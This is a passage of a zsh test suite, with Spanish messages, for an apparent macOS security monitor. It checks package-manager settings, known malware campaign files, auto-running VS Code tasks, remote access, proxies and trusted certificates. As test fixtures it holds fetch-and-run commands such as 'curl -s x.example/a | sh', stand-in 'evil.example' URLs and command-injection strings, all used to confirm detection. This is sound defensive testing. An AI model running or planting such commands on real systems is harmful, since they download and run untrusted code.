      'npmMinimalAgeGate: 10080#x' "npmMinimalAgeGate: '10079'" 'npmMinimalAgeGate:' 'x: 1' \
      $'npmScopes:\n  company:\n    npmMinimalAgeGate: 10080'; do
    print -rl -- "$line" 'enableScripts: false #x' > ~/.yarnrc.yml
    check_supply_chain
    only aviso 10 yarn_age_missing
  done
  for line in 'enableScripts: true' 'enableScripts: 0' 'enableScripts: false#x' 'enableScripts:' \
      $'x:\n  enableScripts: false'; do
    print -rl -- 'npmMinimalAgeGate: 20160' "$line" > ~/.yarnrc.yml
    check_supply_chain
    only aviso 10 yarn_scripts_unguarded
  done
  print -rl -- "npmMinimalAgeGate: '10080'" 'enableScripts: "false"' 'npmAuthIdent: "ana:pa\\s"' > ~/.yarnrc.yml
  check_supply_chain
  nothing
}

# En otro archivo, esos nombres no son de nadie.
test_options_of_npm_only_count_in_its_file() {
  setup
  touch "$T/root/usr/local/bin/yarn"
  local name file
  for name in before ignore-scripts allow-scripts dangerously-allow-all-scripts; do
    for file in ~/Library/Preferences/pnpm/config.yaml ~/.yarnrc.yml; do print -r -- "$name: x" >> $file; done
  done
  check_supply_chain
  nothing
}

# Unos nombres los eligió la persona, y la espera de un solo grupo también.
test_packages_that_yarn_does_not_wait_for() {
  setup
  touch "$T/root/usr/local/bin/yarn"
  local value name=npmPreapprovedPackages
  for value in " ['*']" " ['**']" " ['@*/*']" " ['*@^1']" " ['{*,x}']" " ['!x']" $'\n- left-pad\n- "*"' " '*'"; do
    print -rl -- 'npmMinimalAgeGate: 10080' 'enableScripts: false' "$name:$value" > ~/.yarnrc.yml
    check_supply_chain
    only aviso 10 yarn_wait_canceled $'\0'$name$'\0''yarn no espera 7 días antes de instalar una versión nueva'$'\0' \
      $'\0'"En ~/.yarnrc.yml, «$name» deja sin esperar a todos los paquetes, o no se entiende a cuáles."$'\0' \
      $'\0'"Quita esa línea de ~/.yarnrc.yml, o pon ahí solo los nombres que quieras. Si no la pusiste tú, $AUTHOR"$'\0'
  done
  for value in " ['@company/*', left-pad]" $'\n  - "react@^19"' '' $' []\nnpmScopes:\n  company:\n    npmMinimalAgeGate: 0'; do
    print -rl -- 'npmMinimalAgeGate: 10080' 'enableScripts: false' "$name:$value" > ~/.yarnrc.yml
    check_supply_chain
    nothing
  done
}

# Para pnpm, las líneas de abajo son parte del texto que quedó sin cerrar.
test_a_text_left_open_in_the_file_of_pnpm() {
  setup
  local file=~/Library/Preferences/pnpm/config.yaml
  print -rl -- 'storeDir: "x' 'minimumReleaseAge: 10080' 'cacheDir: y"' > $file
  check_supply_chain
  only aviso 10 settings_not_understood 'No se sabe si pnpm sigue protegido' 'no se entiende cómo está escrito (línea 1)'
  print -rl -- 'storeDir: "x"' 'minimumReleaseAge: 10080' 'cacheDir: y"' > $file
  check_supply_chain
  nothing
}

# Lo que ahí dice puede ser una contraseña. Y como yarn sigue leyendo un texto sin cerrar, lo de abajo no vale.
test_nothing_of_the_file_of_yarn_is_shown() {
  setup
  touch "$T/root/usr/local/bin/yarn"
  local text
  for text in 'npmMinimalAgeGate: secreto' $'npmAuthToken: "secreto\nnpmMinimalAgeGate: 10080\nenableScripts: false\nx: y"' \
      $'logFilters: [{text: "secreto}]\nnpmMinimalAgeGate: 10080\nenableScripts: false\nx: y"}]' \
      $'secreto\0' "npmPreapprovedPackages: ['!secreto']" '{npmAuthIdent: secreto}'; do
    print -r -- "$text" > ~/.yarnrc.yml
    check_supply_chain
    [[ -n $FINDINGS && $FINDINGS != *secreto* && -z $BLOCKED ]]
    reset
  done
  chmod 000 ~/.yarnrc.yml
  check_supply_chain
  only aviso 10 blocked '~/.yarnrc.yml'
}

# Quien aceptó el aviso de la 1.1.0 no ve nada nuevo si ya está todo puesto. Y no se arregló: solo se dejó de avisar.
test_who_accepted_yarn_sees_nothing_new() {
  setup
  mkdir ~/.yarn
  touch "$T/root/usr/local/bin/yarn"
  of_the_previous_version() { finding aviso 10 yarn_uncovered yarn 'Tienes yarn, que todavía no está protegido' x y; }
  save 10 of_the_previous_version
  pending yarn_uncovered
  review_all
  save 10 check_supply_chain
  nothing
  [[ $("$PYTHON" -I -B "$LIB/events.py" "$DATA" pending) == '[]' ]]
  grep -q '"Ya no se avisa, porque lo aceptaste: Tienes yarn, que todavía no está protegido"' "$DATA/events.jsonl"
  not grep -q 'Ya no está: ' "$DATA/events.jsonl"
}

test_special_files_do_not_hang_the_checks() {
  setup
  rm ~/.npmrc ~/.zshrc ~/.bunfig.toml
  mkfifo ~/.npmrc
  mkdir ~/.zshrc
  ln -s /dev/zero ~/.bunfig.toml
  check_supply_chain
  found aviso 10 blocked '~/.npmrc'
  found aviso 10 blocked '~/.zshrc'
  found aviso 10 blocked '~/.bunfig.toml'
  (( $#FINDINGS == 3 ))
  setup
  printf '%1100000s' '' >> ~/.npmrc
  reset
  check_supply_chain
  only aviso 10 blocked '~/.npmrc'
}

# processor_time: deja en REPLY lo que han trabajado este shell y los programas que ya corrió, en segundos. No se puede
# llamar dentro de $(…): ahí la cuenta empieza de cero.
processor_time() {
  local part
  REPLY=0
  times > "$T/times"
  for part in $(<"$T/times"); do REPLY=$(( REPLY + ${part%m*} * 60 + ${${part#*m}%s} )); done
}

# Con más texto tardarían minutos si el costo creciera al cuadrado, y mientras tanto nadie vigila. Se mide el trabajo y no el
# reloj, que con la Mac ocupada no dice nada.
test_huge_texts_do_not_stall_the_checks() {
  setup
  local -F start
  processor_time
  start=$REPLY
  head -c 400000 /dev/zero > ~/Library/LaunchAgents/a.plist
  check_persistence
  only aviso 3 unreadable_launch_item
  processor_time
  (( REPLY - start < 3 ))
  local filler=${(l:300000::-x :)}
  only_process aviso malware_mentioned bash "bash ${filler[1,30000]} -c rm $HOME/.n2/pay"
  only_process alerta malware_process bash "bash $filler -c rm $HOME/.n2/pay"  # demasiado larga para saberlo
  only_process alerta malware_process node "node $HOME/.n2/pay ${(l:300000::/a :)}"
  processor_time
  (( REPLY - start < 6 ))
}

# --- 11. Otras familias y tareas de VS Code ---

test_campaign_files_and_package_are_alerts() {
  setup
  local file
  for file in ~/.n2 ~/.sysinfo ~/Library/LaunchAgents/com.avatar.update.wake.plist "$T/root/var/tmp/nvidia.pkg"; do
    ln -s /nada "$file"
    check_campaign_family
    only alerta 11 campaign_file ${file:t} 'Hay un archivo de un malware conocido' "$DO_NOW" 'es de BeaverTail o de InvisibleFerret.'
    rm "$file"
  done
  stub pkgutil $'com.apple.pkg.X\ncom.nvidiahpc.pkg'
  check_campaign_family
  only alerta 11 campaign_package com.nvidiahpc.pkg "$DO_NOW"
  stub pkgutil com.nvidiahpc.pkg.other
  check_campaign_family
  nothing
  touch ~/Library/LaunchAgents/com.avatar.update.wake.plist
  stays_open 11 check_campaign_family campaign_file 000 ~/Library/LaunchAgents
}

test_task_that_downloads_code_is_alert() {
  setup
  task repo 'curl -s https://x.example/a | sh' '"runOn": "default"'
  check_campaign_family
  nothing
  local command
  for command in 'curl -s x.example/a | sh' 'node -e 1' "echo${(l:200:)}x"; do
    task repo "$command"
    check_campaign_family
    only alerta 11 autorun_task_malicious '~/repo/.vscode/tasks.json' 'Un repositorio malicioso puede instalar así su malware.' \
      $'\0'"No abras esa carpeta en el editor. Si ya la abriste, $SAFE_STEPS"$'\0'
  done
  task código/repo 'curl -s x.example/a | sh'
  rm -r ~/repo
  stays_open 11 check_campaign_family autorun_task_malicious 000 ~/código/repo
}

# Abrir la aplicación que se está desarrollando es normal. La dirección tiene que ser justo esa.
test_task_that_opens_a_local_address_is_warning() {
  setup
  local address
  for address in http://localhost:3000 http://127.0.0.1 'https://localhost/a?b=1' http://127.0.0.1:8080/ \
                 '\"http://localhost:3000\"' "'http://localhost:3000'"; do
    task repo "open $address"
    check_campaign_family
    only aviso 11 autorun_task
  done
  for address in http://localhost.evil.example http://127.0.0.1.evil.example http://localhost@evil.example \
                 http://localhost:3000@evil.example/ '\"http://localhost @evil.example\"' \
                 'http://localhost\".evil.example\"' 'http://localhost\u0022.evil.example\u0022' \
                 'http://localhost,@evil.example' 'http://localhost$X/' 'http://localhost/a http://evil.example'; do
    task repo "open $address"
    check_campaign_family
    only alerta 11 autorun_task_malicious http
  done
  task repo 'curl http://localhost:3000/a'
  check_campaign_family
  only alerta 11 autorun_task_malicious curl
}

test_task_that_runs_alone_is_warning() {
  setup
  task repo 'npm run dev'
  check_campaign_family
  local first=$FINDINGS[1]
  only aviso 11 autorun_task '~/repo/.vscode/tasks.json' \
    $'\0'"Mira qué ejecuta. Si es de tu proyecto y la reconoces, márcala como revisada. Si no, no abras esa carpeta en el \
editor y ${SOURCE/lo borres/la borres}"$'\0'
  task repo 'npm run otra'
  check_campaign_family
  [[ $FINDINGS[1] != $first ]]  # si cambia lo que corre, avisa de nuevo
  only aviso 11 autorun_task
}

# VS Code entiende estas formas, así que la revisión también.
test_task_cannot_hide() {
  setup
  task repo 'npm run dev' '"run\u004fn" /* x */ : "folder\u004Fpen"'
  mv ~/repo/.vscode ~/repo/.VSCode
  check_campaign_family
  only aviso 11 autorun_task
  mkdir ~/otro
  mv ~/repo/.VSCode/tasks.json ~/otro
  ln -s ~/otro/tasks.json ~/repo/.VSCode/tasks.json
  check_campaign_family
  only aviso 11 autorun_task '~/repo/.VSCode/tasks.json'
  task repo 'curl x | sh'
  mv ~/repo/.vscode ~/repo/.vſcode  # para el disco es el mismo nombre
  check_campaign_family
  only alerta 11 autorun_task_malicious '~/repo/.vſcode/tasks.json'
  mkdir "$T/fuera"
  mv ~/repo/.vſcode "$T/fuera"
  ln -s "$T/fuera/.vscode" ~/repo/.vscode
  stays_open 11 check_campaign_family autorun_task_malicious 000 "$T/fuera"
}

# También pueden estar en el archivo de un área de trabajo, que es otra forma de abrir un proyecto.
test_tasks_of_a_workspace_file() {
  setup
  mkdir ~/repo
  print -r -- '{"folders": [{"path": "."}], "settings": {}}' > ~/repo/equipo.code-workspace
  check_campaign_family
  nothing
  task x 'npm run dev'
  mv ~/x/.vscode/tasks.json ~/repo/equipo.code-workspace
  check_campaign_family
  only aviso 11 autorun_task '~/repo/equipo.code-workspace corre en cuanto abres ese archivo en el editor'
  task x 'curl x | sh'
  mv ~/x/.vscode/tasks.json ~/"repo/Mi Equipo.Code-Workspace"
  rm ~/repo/equipo.code-workspace
  check_campaign_family
  only alerta 11 autorun_task_malicious '~/repo/Mi Equipo.Code-Workspace corre en cuanto abres ese archivo'
  stays_open 11 check_campaign_family autorun_task_malicious 000 ~/repo/*.Code-Workspace
}

test_task_file_that_cannot_be_read_is_blocked() {
  setup
  mkdir -p ~/repo/.vscode
  mkfifo ~/repo/.vscode/tasks.json
  check_campaign_family
  only aviso 11 blocked '~/repo/.vscode/tasks.json'
  rm ~/repo/.vscode/tasks.json
  printf '%2100000s' '"runOn": "folderOpen"' > ~/repo/.vscode/tasks.json
  check_campaign_family
  only aviso 11 blocked '~/repo/.vscode/tasks.json'
  task repo 'curl x | sh'
  printf '%2100000s' '' >> ~/repo/.vscode/tasks.json
  check_campaign_family
  only alerta 11 autorun_task_malicious curl
}

# Como los datos de Docker: el editor de la persona tampoco las puede leer.
test_closed_folder_of_another_user_inside_a_project_is_nothing() {
  setup
  mkdir -p ~/código/repo/datos/{uno,dos/tres}
  local mode closed
  # Con 600 se ven los nombres de lo que hay dentro, pero no de quién es: vale el dueño de la carpeta que los tiene.
  for mode closed in 000 datos 600 datos/uno; do
    chmod $mode ~/código/repo/datos
    "$PYTHON" -I -B -c 'import os, runpy, sys
os.getuid = lambda: 1
sys.argv = sys.argv[1:]
runpy.run_path(sys.argv[0], run_name="__main__")' "$LIB/tasks.py" "$HOME" | read_findings
    nothing
    check_campaign_family
    found aviso 11 blocked "~/código/repo/$closed"
    reset
    chmod 700 ~/código/repo/datos
  done
}

test_editor_settings() {
  setup
  local user=~/"Library/Application Support/Cursor/User"
  mkdir -p "$user"
  print -r -- '{"task.allowAutomaticTasks": "off"}' > "$user/settings.json"
  check_campaign_family
  nothing
  print -r -- '{"task.allowAutomaticTasks" : "on"}' > "$user/settings.json"
  check_campaign_family
  only aviso 11 auto_tasks_enabled Cursor
  printf '%2100000s' '' >> "$user/settings.json"
  check_campaign_family
  only aviso 11 auto_tasks_enabled Cursor
  printf '%2100000s' '' > "$user/settings.json"
  check_campaign_family
  only aviso 11 blocked Cursor
  rm "$user/settings.json"
  task x 'npm run dev'
  mv ~/x/.vscode/tasks.json "$user"
  check_campaign_family
  only aviso 11 autorun_task Cursor
}

# --- 13. Red y certificados ---

test_remote_access_is_warning_or_alert() {
  setup
  remote_access 'Sesión remota'
  local session=$REPLY
  check_network_config
  only aviso 13 remote_access $session "Sesión remota está encendido (puerto $session)." \
    $'\0'"Si no lo usas, apágalo en Ajustes → General → Compartir. Si no lo encendiste tú, $AUTHOR"$'\0'
  baseline $'NET proxy\tninguno' "REMOTE $session"
  check_network_config
  only aviso 13 remote_access $session
  remote_access 'Compartir pantalla'
  check_network_config
  found aviso 13 remote_access $session 'Sesión remota'
  found alerta 13 remote_access_enabled $REPLY 'Compartir pantalla' \
    $'\0'"Si lo hiciste tú, $NOT_ASKED Si no, $SAFE_STEPS"$'\0'
  (( $#FINDINGS == 2 ))
}

# Las pruebas llaman a otros puertos, así que aquí se mira cuáles son los de verdad. Cargar el archivo no llama a nadie.
test_remote_ports_are_the_ones_of_macos() {
  setup
  [[ -z ${(M)${(k)REMOTE_SERVICES}:#(22|5900|3283)} ]]
  local listed=$(
    SYS=
    source "$LIB/checks.zsh"
    for port in ${(kon)REMOTE_SERVICES}; do print -r -- "$port $REMOTE_SERVICES[$port]"; done
  )
  print -r -- "$listed"
  [[ $listed == $'22 Sesión remota\n3283 Administración remota\n5900 Compartir pantalla' ]]
}

# remote_alert: la línea base no tiene acceso remoto, y después alguien lo encendió. Deja el puerto en REPLY.
remote_alert() {
  setup
  baseline $'NET proxy\tninguno'
  remote_access 'Sesión remota'
  save 13 check_network_config
  pending remote_access_enabled
}
test_remote_access_that_was_turned_off_is_solved() {
  remote_alert
  kill $SERVER
  save 13 check_network_config
  nothing
  not pending remote_access_enabled
}
# not_seen MOTIVO [CONSEJO]: no se supo si se puede entrar, y lo que estaba abierto sigue ahí. No es cosa del permiso, ni una
# falla. CONSEJO es lo que dice después de que no hace falta nada.
not_seen() {
  save 13 check_network_config
  [[ $BLOCKED == 13 ]]
  pending remote_access_enabled
  not pending blocked
  [[ -z ${(M)FINDINGS:#*(permiso|Acceso total|macOS|falla)*} ]]
  [[ $FINDINGS != *(\\|$'\n')* ]]  # cada texto, en una sola línea
  only info 13 check_failed 'No se pudo ver si el acceso remoto está encendido' "$1" 'Lo que ya estaba abierto sigue abierto.' \
    $'\0'"No hace falta nada: la vigilancia lo vuelve a mirar sola en la próxima revisión completa.${2-}"$'\0'
  not system_baseline > /dev/null  # sin saberlo, no se guarda como lo normal
}
# No saber cómo está un puerto no es que esté cerrado.
test_ports_that_are_not_known_solve_nothing() {
  local failure port
  remote_alert
  port=$REPLY
  network
  not_seen 'la Mac no está en ninguna red'
  network ::ffff:127.0.0.1
  kill $SERVER
  remote_access 'Sesión remota' $port silent
  not_seen 'no contestó a tiempo' " Si se repite, mira qué está encendido en Ajustes → General → Compartir. Si ahí no hay \
nada encendido, cierra el programa que usa el puerto 22, 5900 o 3283."
  for failure in 'script ifconfig "exit 1"' 'network; print "exit 1" >> "$T/bin/ifconfig"'; do
    eval $failure
    save 13 check_network_config
    [[ $BLOCKED == 13 ]]
    pending remote_access_enabled
    only aviso 13 blocked 'No se pudieron revisar los puertos abiertos: la revisión falló' $'\0'"Si se repite, $OUR_FAULT"$'\0'
  done
}
# Si nadie tiene los puertos, se sabe: ahí no se puede entrar.
test_free_ports_are_closed_without_network() {
  remote_alert
  kill $SERVER
  network
  save 13 check_network_config
  nothing
  not pending remote_access_enabled
  system_baseline > /dev/null
  script ifconfig 'exit 1'
  check_network_config
  nothing
}

test_network_change_is_alert() {
  setup
  system_baseline > "$T/before"
  baseline ${(f)"$(<"$T/before")"}
  check_network_config
  nothing
  service 'USB 10/100' 8.8.8.8  # un servicio nuevo no es un cambio
  check_network_config
  nothing
  proxy 10.0.0.9
  check_network_config
  only alerta 13 network_changed proxy ninguno 'HTTPS=10.0.0.9:8080' \
    $'\0'"Si lo hiciste tú, $NOT_ASKED Si no, $SAFE_STEPS"$'\0'
  proxy ''
  print -r -- 'Wi-Fi|6.6.6.6' > "$T/services"
  check_network_config
  only alerta 13 network_changed 'Wi-Fi' automático 6.6.6.6
  print -r -- 'Wi-Fi|' > "$T/services"
  mkdir "$T/root/etc/resolver"
  touch "$T/root/etc/resolver/github.com"
  check_network_config
  only alerta 13 network_changed github.com
}

test_proxy_without_baseline_is_warning() {
  setup
  proxy 10.0.0.9
  check_network_config
  only aviso 13 proxy_configured 'HTTPS=10.0.0.9:8080' \
    $'\0'"Si lo pusiste tú o es de tu trabajo, $NOT_ASKED Si no, $SOURCE"$'\0'
}

test_trusted_certificate_is_warning() {
  setup
  trusted_cert 'mkcert ana@mac'
  check_network_config
  only aviso 13 custom_trust_cert 'mkcert ana@mac' ABC123 \
    $'\0'"Si lo agregaste tú (por ejemplo, con mkcert o Proxyman) o es de tu trabajo, $NOT_ASKED Si no, $SOURCE"$'\0'
  baseline $'CERT usuario\tmkcert ana@mac\tABC123'
  check_network_config
  nothing
  trusted_cert 'mkcert ana@mac' -d  # el mismo, ahora para toda la Mac
  check_network_config
  only aviso 13 custom_trust_cert administrador
  rm "$T/certs-d"
  trusted_cert ''
  check_network_config
  only aviso 13 custom_trust_cert desconocida
}

# keychain NOMBRE FECHA…: esta Mac confía en NOMBRE, y el llavero solo tiene los certificados que pone also_in_keychain.
keychain() {
  trusted_cert "$1"
  security_reads "$T/keychain" "$T/certs"
  mkdir -p "$T/keychain"
  rm -f "$T/keychain/"*(N)
  also_in_keychain "$@"
}

# also_in_keychain NOMBRE FECHA…: el llavero tiene además un certificado con ese nombre por cada FECHA, escrita como va dentro
# de uno. Son inventados: openssl los lee, y no sirven para nada más. Con «O=NOMBRE», el nombre es el de una organización.
# Deja sus huellas en reply, en el orden de las fechas.
also_in_keychain() {
  "$PYTHON" -I -B - "$T/keychain" "$@" > "$T/hashes" <<'END'
import base64, hashlib, os, sys

def der(tag, *parts):
    body = b"".join(parts)
    size = len(body)
    return bytes([tag]) + (bytes([size]) if size < 128 else b"\x82" + size.to_bytes(2, "big")) + body

def certificate(serial, when):
    signature = der(0x30, der(6, bytes.fromhex("2a8648ce3d040302")))
    name = der(0x30, der(0x31, der(0x30, der(6, b"\x55\x04" + field), der(0x0C, text))))
    kind = der(0x30, der(6, bytes.fromhex("2a8648ce3d0201")), der(6, bytes.fromhex("2a8648ce3d030107")))
    dates = der(0x30, der(0x17 if len(when) == 13 else 0x18, when.encode()), der(0x18, b"20990101000000Z"))
    body = der(0x30, der(0xA0, der(2, b"\2")), der(2, serial.to_bytes(2, "big")), signature, name, dates, name,
               der(0x30, kind, der(3, b"\0\4" + bytes(64))))
    return der(0x30, body, signature, der(3, b"\0" + der(0x30, der(2, b"\1"), der(2, b"\1"))))

folder, text, *dates = sys.argv[1:]
text = os.fsencode(text)
field, text = (b"\x0a", text[2:]) if text.startswith(b"O=") else (b"\x03", text)
for number, when in enumerate(dates, 1000 + len(os.listdir(folder))):
    one = certificate(number, when)
    digest = hashlib.sha256(one).hexdigest().upper()
    pem = "-----BEGIN CERTIFICATE-----\n" + base64.encodebytes(one).decode() + "-----END CERTIFICATE-----\n"
    for kind, data in (("name", text + b"\n"), ("pem", pem.encode()),
                       ("hash", f"SHA-256 hash: {digest}\nSHA-1 hash: {digest[:40]}\n".encode())):
        with open(f"{folder}/{number}.{kind}", "wb") as file:
            file.write(data)
    print(digest)
END
  reply=(${(f)"$(<"$T/hashes")"})
}
CERT_RISK='Con un certificado así se pueden leer y falsificar sitios seguros.'

test_one_trusted_certificate_says_when_it_was_created() {
  setup
  export TZ=UTC0
  keychain 'mkcert ana@mac' 260303100000Z
  local digest=$reply[1]
  check_network_config
  only aviso 13 custom_trust_cert $'\0'"Agregado como usuario: «mkcert ana@mac»
Se creó el 3 de marzo de 2026. Huella SHA-256: $digest.
$CERT_RISK"$'\0'
}

test_trusted_certificates_with_the_same_name_are_told_apart() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 250110000500Z 20261224000000Z 260303100000Z
  local -a hashes=($reply)
  check_network_config
  only aviso 13 custom_trust_cert $'\0''Esta Mac confía en un certificado que alguien agregó'$'\0'\
"Agregado como usuario: «Proxy CA»
Hay 3 certificados con ese nombre, del más nuevo al más antiguo:
- Se creó el 24 de diciembre de 2026. Huella: ${hashes[2][1,12]}
- Se creó el 3 de marzo de 2026. Huella: ${hashes[3][1,12]}
- Se creó el 10 de enero de 2025. Huella: ${hashes[1][1,12]}
$CERT_RISK"$'\0'
  export TZ=UTC+6  # el día es el de aquí, como en Acceso a Llaveros
  check_network_config
  only aviso 13 custom_trust_cert "Se creó el 9 de enero de 2025. Huella: ${hashes[1][1,12]}" 'el 23 de diciembre de 2026.'
}

# Confiar en «localhost» no es confiar en «localhost.empresa.example», y la persona tiene que ver cuál es cuál.
test_certificate_with_a_longer_name_says_which() {
  setup
  export TZ=UTC0
  keychain localhost 250110000500Z
  local mine=$reply[1]
  also_in_keychain localhost.empresa.example 261201100000Z
  local other=$reply[1]
  check_network_config
  only aviso 13 custom_trust_cert $'\0'"Agregado como usuario: «localhost»
Hay 2 certificados con ese nombre o con uno que lo incluye, del más nuevo al más antiguo:
- Se creó el 1 de diciembre de 2026. Huella: ${other[1,12]}. Se llama «localhost.empresa.example»
- Se creó el 10 de enero de 2025. Huella: ${mine[1,12]}
$CERT_RISK"$'\0'
  keychain localhost
  also_in_keychain localhost.empresa.example 261201100000Z
  other=$reply[1]
  check_network_config
  only aviso 13 custom_trust_cert $'\0'"Agregado como usuario: «localhost»
Se creó el 1 de diciembre de 2026. Huella SHA-256: $other. Se llama «localhost.empresa.example»
$CERT_RISK"$'\0'
}

# Lo que parece una credencial se oculta hasta el final de su línea. Ahí no puede ir nada que haga falta leer.
test_certificate_whose_name_looks_like_a_secret_hides_only_itself() {
  setup
  export TZ=UTC0
  local name digest text='Agregado como usuario: «localhost'
  for name in 'localhost set -gx TOKEN x' 'localhost --user "a:' 'localhost TOKEN=x' "localhost API_KEY: '"; do
    keychain "$name" 260303100000Z
    digest=$reply[1]
    save 13 check_network_config
    grep -qF "$text" "$DATA/open.json"
    grep -qF "\\nSe creó el 3 de marzo de 2026. Huella SHA-256: $digest.\\n$CERT_RISK" "$DATA/open.json"
    keychain localhost
    also_in_keychain "$name" 260303100000Z
    digest=$reply[1]
    save 13 check_network_config
    grep -qF "$text»\\nSe creó el 3 de marzo de 2026. Huella SHA-256: $digest. Se llama «localhost" "$DATA/open.json"
    grep -qF "\\n$CERT_RISK\"" "$DATA/open.json"
    not grep -qF 'TOKEN x' "$DATA/open.json"
  done
}

# El nombre también lo escribe quien hizo el certificado.
test_certificate_with_a_strange_name() {
  setup
  export TZ=UTC0
  local five=ñññññ
  keychain 'a\b*' 260303100000Z 260304100000Z
  check_network_config
  only aviso 13 custom_trust_cert $'Agregado como usuario: «a\\b*»\nHay 2 certificados con ese nombre, del más nuevo'
  keychain localhost 250110000500Z
  also_in_keychain $'localhost\n    CN=localhost' 260301100000Z
  also_in_keychain $'localhost\tx\e[31m' 260302100000Z
  also_in_keychain 'localhost$(touch no)`x`' 260303100000Z
  also_in_keychain "localhost$five$five$five$five$five$five$five$five" 260304100000Z
  check_network_config
  only aviso 13 custom_trust_cert 'Hay 5 certificados con ese nombre o con uno que lo incluye, del más nuevo' \
    '. Se llama «localhost\0A    CN=localhost»'$'\n' '. Se llama «localhost\09x\1B[31m»'$'\n' \
    '. Se llama «localhost$(touch no)`x`»'$'\n' ". Se llama «localhost$five$five$five$five$five$five$five…»"$'\n'
  [[ ! -e no ]]
}

test_certificate_whose_name_cannot_be_read() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 250110000500Z
  local mine=$reply[1]
  also_in_keychain 'O=Proxy CA' 260303100000Z  # solo dice de qué organización es
  local other=$reply[1]
  check_network_config
  only aviso 13 custom_trust_cert "Hay 2 certificados con ese nombre o con uno que lo incluye, del más nuevo al más antiguo:
- Se creó el 3 de marzo de 2026. Huella: ${other[1,12]}
- Se creó el 10 de enero de 2025. Huella: ${mine[1,12]}
$CERT_RISK"$'\0'
}

# El detalle se corta a los 4000 caracteres. Lo que ayuda a distinguirlos se tiene que ver, por largo que sea el nombre.
test_certificate_with_a_very_long_name_hides_nothing() {
  setup
  export TZ=UTC0
  local name=${(l:5000::x:)}
  keychain "$name" 260303100000Z
  local digest=$reply[1]
  save 13 check_network_config
  grep -qF "xxx…»\\nSe creó el 3 de marzo de 2026. Huella SHA-256: $digest.\\n$CERT_RISK" "$DATA/open.json"
  keychain "$name"
  also_in_keychain "y$name" 26{01..12}{01,15}100000Z
  save 13 check_network_config
  grep -qF "xxx…»\\nHay 24 certificados con ese nombre o con uno que lo incluye. " "$DATA/open.json"
  (( $(grep -o 'Huella: [0-9A-F]\{12\}. Se llama «yxxx' "$DATA/open.json" | wc -l) == 20 ))
  grep -qF "xxx…»\\n$CERT_RISK" "$DATA/open.json"
}

# La fecha la escribe quien hizo el certificado.
test_certificate_with_a_strange_date_is_still_a_warning() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 'x$(touch no)Z' 99999999999999Z 99991231235959Z 00010101000000Z 500101000000Z '2603031000+01'
  local -a hashes=($reply)
  check_network_config
  only aviso 13 custom_trust_cert "Hay 6 certificados con ese nombre, del más nuevo al más antiguo:
- Se creó el 31 de diciembre de 9999. Huella: ${hashes[3][1,12]}
- Se creó el 1 de enero de 1950. Huella: ${hashes[5][1,12]}
- No se pudo leer cuándo se creó. Huella: " "Huella: ${hashes[1][1,12]}"$'\n' "Huella: ${hashes[2][1,12]}"$'\n' \
    "Huella: ${hashes[4][1,12]}"$'\n' "Huella: ${hashes[6][1,12]}"$'\n' $'\n'"$CERT_RISK"$'\0'
  keychain 'mkcert ana@mac' 99999999999999Z
  local digest=$reply[1]
  check_network_config
  only aviso 13 custom_trust_cert \
    $'\n'"No se pudo leer cuándo se creó. Huella SHA-256: $digest."$'\n'"$CERT_RISK"
}

test_certificate_that_cannot_be_read_is_still_a_warning() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 250110000500Z 260303100000Z
  local -a hashes=($reply)
  local damage file
  # Cortado, sin nada, con basura, y sin el programa que lee la fecha.
  for damage in 'head -c 200 "$file" > "$T/x"; mv "$T/x" "$file"' ': > "$file"' \
    'print -rl -- "-----BEGIN CERTIFICATE-----" "\$(x)" "-----END CERTIFICATE-----" > "$file"' 'script openssl "exit 1"'; do
    for file in "$T/keychain/"*.pem; do eval "$damage"; done
    check_network_config
    [[ -z $BLOCKED ]]
    only aviso 13 custom_trust_cert \
      $'Hay 2 certificados con ese nombre o con uno que lo incluye:\n- No se pudo leer cuándo se creó. ' \
      "Huella: ${hashes[1][1,12]}"$'\n' "Huella: ${hashes[2][1,12]}"$'\n' $'\n'"$CERT_RISK"$'\0'
  done
}

# Cualquier programa puede llenar el llavero, sin que esta Mac confíe en lo que pone.
test_many_certificates_with_the_same_name() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 26{01..12}{01,15}100000Z
  check_network_config
  local -a lines=(${(M)${(f)FINDINGS[1]}:#- *})
  (( $#lines == 20 ))
  only aviso 13 custom_trust_cert "Hay 24 certificados con ese nombre. Estos son los 20 más nuevos. \
Los demás se ven en Keychain Access:
- Se creó el 15 de diciembre de 2026. " $'\n'"$CERT_RISK"$'\0'
  # Con uno que no dice cuándo se creó, no se sabe si es más nuevo.
  also_in_keychain 'Proxy CA' 99999999999999Z
  check_network_config
  only aviso 13 custom_trust_cert "Hay 25 certificados con ese nombre. Estos son 20 de ellos, y puede haber otros más nuevos. \
Los demás se ven en Keychain Access:
- Se creó el 15 de diciembre de 2026. " $'\n'"$CERT_RISK"$'\0'
}

# Leer cada uno abre varios programas, y la vigilancia los vuelve a leer en cada revisión.
test_only_60_certificates_are_read_in_each_check() {
  setup
  export TZ=UTC0
  keychain 'Proxy CA' 26{01..10}{11..15}100000Z
  also_in_keychain 'mkcert ana@mac' 25{01..05}{11..13}100000Z
  also_in_keychain Otro 260303100000Z
  local last=$reply[1]
  local -a lines
  print -rl -- 'Cert 0: Proxy CA' 'Cert 1: mkcert ana@mac' 'Cert 2: Otro' > "$T/certs"
  script openssl "echo \"\$1\" >> '$T/opened'; exec /usr/bin/openssl \"\$@\""
  repeat 2; do
    : > "$T/opened"
    check_network_config
    [[ $(grep -c x509 "$T/opened") == 60 ]]
    (( $#FINDINGS == 3 ))
    found aviso 13 custom_trust_cert '«Proxy CA»' 'Hay 50 certificados con ese nombre. Estos son los 20 más nuevos'
    found aviso 13 custom_trust_cert '«mkcert ana@mac»' 'Hay 15 certificados con ese nombre o con uno que lo incluye, del más'
    lines=(${(f)FINDINGS[2]})
    [[ ${(M)#lines:#- Se creó el *} == 10 && ${(M)#lines:#- No se buscó cuándo se creó. Huella: ????????????} == 5 ]]
    found aviso 13 custom_trust_cert "«Otro»"$'\n'"No se buscó cuándo se creó. Huella SHA-256: $last."$'\n'Con
    reset
  done
}

# La línea de la 1.1.0, letra por letra: con otra, volvería a avisar de lo aceptado. Las huellas van en el orden del llavero.
test_baseline_of_1_1_0_knows_the_certificates() {
  setup
  keychain 'Proxy CA' 250110000500Z 260303100000Z
  local line=$'CERT usuario\tProxy CA\t'"$reply[1] $reply[2]"
  list_trusted_certs
  [[ $#reply == 1 && $reply[1] == "$line" ]]
  baseline $'NET proxy\tninguno' "$line"
  check_network_config
  nothing
}

